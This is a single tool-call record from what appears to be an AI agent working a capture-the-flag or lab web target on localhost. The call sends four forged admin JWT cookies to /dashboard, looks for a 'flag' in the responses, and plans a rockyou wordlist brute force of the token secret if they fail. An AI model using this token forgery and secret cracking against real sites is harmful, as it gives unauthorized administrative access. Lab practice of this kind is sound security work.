# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 验证4个伪造JWT访问/dashboard的有效性

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若任一响应偏离1847B基线或含flag则命中，否则标记负向并继续rockyou爆破","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32791","concurrent":4,"headers":"Cookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ.Jj1aKmHIymSBB-h0kXatfZuUjpx8JjchY3HdbbqoDSc; session=eyJ1c2VyX2lkIjoxMDAzMn0.ahf2yA.EZlmhpFJjws8Ub9CZlaF9sbmxIs\nCookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ.Xycqc2okqOqfC8xUBRvsUdV_UsS6rBJ8JUN7ZIkWv3g; session=eyJ1c2VyX2lkIjoxMDAzMn0.ahf2yA.EZlmhpFJjws8Ub9CZlaF9sbmxIs\nCookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ.AI4GQc1LGG8UgZQIUvLim4LiJJL6xNWxqL217mVUS9c; session=eyJ1c2VyX2lkIjoxMDAzMn0.ahf2yA.EZlmhpFJjws8Ub9CZlaF9sbmxIs\nCookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ.y77RNDiElPf0p0W0WYDCAQ8-yT8bMrHb_CCKvsmKZQc; session=eyJ1c2VyX2lkIjoxMDAzMn0.ahf2yA.EZlmhpFJjws8Ub9CZlaF9sbmxIs","keyword":"flag","max-body-size":8192,"method":"GET","paths":"/dashboard\n/dashboard\n/dashboard\n/dashboard","redirect-times":0,"timeout":10},"human_readable_thought":"验证4个伪造JWT访问/dashboard的有效性","identifier":"verify_forged_jwt_tokens","next_movements":[{"id":"verify_forged_jwt_tokens","op":"doing"}]}
```

